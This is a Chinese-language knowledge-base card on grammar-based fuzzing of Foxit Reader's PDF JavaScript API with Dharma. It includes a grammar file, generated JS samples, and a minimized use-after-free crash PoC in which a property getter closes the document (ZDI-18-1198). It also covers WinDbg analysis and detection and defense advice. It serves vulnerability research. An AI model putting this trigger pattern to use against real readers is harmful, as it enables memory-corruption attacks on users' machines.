---
id: code-analysis-dynamic-fuzzing-dharma-grammar-pdf-js-api-foxit
title: Dharma 语法模糊器 fuzz PDF 阅读器 JS API：%section% 三段式模板 + 把 getter 重入崩溃模式写成 free 变量，生成 try/catch JS 嵌入 PDF 喂 Foxit Reader
type: scenario
domain: code-analysis
path: code-analysis/dynamic/fuzzing
technique: dharma-grammar-fuzz-pdf-js-api
tags:
- fuzzing
- dharma
- grammar-based
- pdf
- foxit
- javascript
- api-fuzz
- uaf
- fuzz-logic
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1359
  verified_at: '2026-12-17T12:27:40+08:00'
  notes: 已对照原文与15张图片核对：Dharma 命令行参数（图04）、%%section%% 三段式语法（图03/08）、addField 四参数 API 文档（图06）、基础/扩展语法与生成样例（图08-10）、加入 free getter 后的模板与生成样例（图11-13）均与卡内 PoC 一致；图01/02/14/15 的 getter 重入崩溃与 WinDbg 崩溃点已由关联模式卡覆盖。原文无 CVE 编号、无受影响版本区间；未在本库复跑。
url: /docs/code-analysis/dynamic/fuzzing/code-analysis-dynamic-fuzzing-dharma-grammar-pdf-js-api-foxit/
draft: false
kb_aliases:
- Dharma 语法模糊器
- Dharma grammar fuzz
- fuzz logics with Dharma
- Dharma .dg 模板
- PDF JS API fuzz
- addField 模糊测试
- Foxit Reader fuzz
- 语法模糊测试
---

## 一句话结论

想用语法模糊器批量挖 PDF 阅读器 JS API 的 bug：用 Dharma 写 `.dg` 语法文件（`%%section := value / variable / variance` 三段），把 API 签名（如 `this.addField(cName, cFieldType, nPageNum, oCoords)`）拆成变量与 `%repeat%`/`%range%`/`%choice%` 生成器，再把已知崩溃模式（`Object.defineProperty` getter 里 `closeDoc()` 释放文档对象）做成 `free` 变量塞进属性赋值，生成带 `try/catch` 的 JS → 嵌入 PDF → 喂 Foxit Reader，即可批量产出同类 UAF 崩溃（原文据此找到 ZDI-18-1198 等）。

## 原理

- **Dharma** 是 Mozilla 的基于语法的迭代式模糊器（grammar-based fuzzer）：`dharma -grammars file.dg` 按语法文件反复生成文本，`-count` 控制数量、`-seed` 复现随机种子、`-format`/`-prefix`/`-suffix`/`-template` 控制输出，`-recursion-limit` 防递归爆炸，`-server` 可经 `-server-host/-server-port` 提供生成服务。
- **语法文件三段**：`%%section := value` 放模板与变量定义（`definition := ...`，引用用 `+var+`，内置生成器如 `+common:character+`、`+common:digit+`、`+common:bool+`、`%repeat%(...)`、`%range%(a-b)`、`%choice%(...)`）；`%%section := variable` 放动态变量；`%%section := variance` 放 `main := +definition+` 等变体组合。
- **把 API 签名参数化**：按 Acrobat API 文档，`addField(cName, cFieldType, nPageNum, oCoords)` 四参数分别建模：cName=`%repeat%(+common:character+)`、cFieldType 枚举 7 种字段类型、nPageNum=`%range%(1-2)`、oCoords 四个 `+common:digit+` 组成的数组 → 生成 `var foo = this.addField("XY", "combobox", 1, [8,9,7,0]);`。
- **扩展成调用序列**：增加 `setProperty := foo.+fieldProperties+;`、`wrapper := try { +setProperty+ } catch (e) {}`、`builder := %repeat%(+wrapper+)`，`fieldProperties` 枚举 `comb`/`display`/`textSize` 属性及取值（`display.%choice%(visible,hidden,noPrint,noView)`、`textSize %range%(0-32767)`），避免一次异常终止整个脚本。
- **把崩溃模式写成变量（fuzz logic）**：从 ZDI-18-1157 的 getter 重入 UAF 模式得到思路，在模板里加 `var free = [1]; Object.defineProperty(free, "0", {get: function () { app.activeDocs[0].closeDoc(); return +common:digit+;}}) ;`，并让 `combValues`/`displayValues` 也可取 `free`，从而让生成器不断尝试把会触发 getter 的 `free` 赋给字段属性 → 触发 UAF。
- **投递**：生成的 JS 用 PDF 工具（如 Didier Stevens 的 PDF 工具）嵌入 PDF，喂 Foxit Reader 运行；崩溃后最小化 PoC（minimized：`var free = [1]; ... addField(...); try { foo.display = free; } catch(e) {}`）并做 WinDbg 分析（`mov eax,[ebx]` → `call [eax+168h]`，ebx 指向 free-ed 堆块）。

## 触发条件

- 有可被 JS 驱动的目标程序（原文为 Foxit Reader，PDF JS API），且已知一种崩溃模式可泛化。
- 能写 Dharma 语法文件并安装 Dharma（Linux 命令行）。
- 有把 JS 嵌入目标文件格式（PDF）的工具与可崩溃复现的分析环境（WinDbg）。

## 利用步骤

1. 写基础语法（`hello +stuff+!` 三段式），`dharma -grammars blog.dg` 验证输出。
2. 按 API 文档建模目标函数（`addField` 四参数）为 `definition`，加 `main := +definition+`。
3. 加 try/catch 包装 + `builder := %repeat%(+wrapper+)` 生成属性赋值序列，并枚举属性及其值域。
4. 在模板头部加 `free` getter（`app.activeDocs[0].closeDoc()`）并在属性取值中加入 `free`，把 UAF 模式混入生成空间。
5. `dharma -grammars file.dg -count N -seed S` 批量生成 JS，嵌入 PDF。
6. 喂 Foxit Reader 跑；崩溃者用 WinDbg 看是否 `mov eax,[reg]` 读已释放对象 → `call [eax+off]`，最小化 PoC 后报 ZDI。

## PoC

语法文件（原文核心片段，节选）：

```text
%% ################################
%section% := value

definition :=
    var free = [1];\n\nObject.defineProperty(free, "0", {get: function () { app.activeDocs[0].closeDoc(); return +common:digit+;}});\n\nvar foo = this.addField("+cName+", "+cFieldType+", +nPageNum+, +oCoords+);\n\n

fieldProperties :=
    comb = +combValues+
    display = +displayValues+
    textSize = %range%(0-32767)

displayValues :=
    display.%choice%(visible,hidden,noPrint,noView)
    free

combValues :=
    +common:bool+
    free

cName :=
    %repeat%(+common:character+)

cFieldType :=
    button
    checkbox
    combobox
    listbox
    radiobutton
    signature
    text

nPageNum :=
    %range%(1-2)

oCoords :=
    [+common:digit+,+common:digit+,+common:digit+,+common:digit+]

main :=
    +definition++builder+
```

生成样例（`dharma -grammars ...` 输出，节选）：

```javascript
var free = [1];
Object.defineProperty(free, "0", {get: function () { app.activeDocs[0].closeDoc(); return 5;}});
var foo = this.addField("JvuuZZxwDgvDLCkapAlvfvEEp", "radiobutton", 1, [9,7,7,9]);
try { foo.comb = free; } catch (e) {}
try { foo.textSize = 14763; } catch (e) {}
try { foo.display = display.noView; } catch (e) {}
```

最小化崩溃 PoC（ZDI-18-1198）：

```javascript
var free = [1];
Object.defineProperty(free, "0", {get: function () { app.activeDocs[0].closeDoc(); return 9;}});
var foo = this.addField("H1f3peel1y", "checkbox", 1, [8,4,9,3]);
try { foo.display = free; } catch(e) {}
```

## 变体与关联

- 被泛化的原崩溃模式与 UAF 分析：[[code-analysis-vuln-discovery-pattern-javascript-getter-reentrancy-uaf-pdf-api]]。
- 同目标的其它 fuzz 思路：[[code-analysis-dynamic-fuzzing-closed-source-viewer-exit-instrumentation-last-basic-block]]（闭源查看器退出桩）、[[code-analysis-dynamic-fuzzing-peach-dns-protocol-pit-modeling]]（另一种语法建模模糊器 Peach）。
- 变体：语法里可继续加其它 API（如 createIcon 等）、其它属性、其它对象（`try` 包多个属性赋值）；也可换目标为其它支持 JS 的文档/富客户端程序。
- 边界：Dharma 只生成文本，不负责覆盖率反馈；依赖目标响应（崩溃）做筛选；对无 JS 或 API 受限的版本无效。

## 检测与防御

- 检测：PDF 中含 `Object.defineProperty(... get ... closeDoc ...)`、`app.activeDocs`、`addField`/`createIcon` 等 JS 连接动作；进程解析 PDF 时在 API 调用处读已释放堆对象崩溃。
- 防御：阅读器及时打补丁（Foxit 修复 ZDI-18-1157/1198 等）；在 JS 引擎/API 中对对象释放做引用计数或调用前后校验对象存活；禁用 PDF JS；沙箱运行阅读器；对自动化 fuzz 产出做崩溃去重与修复跟踪。
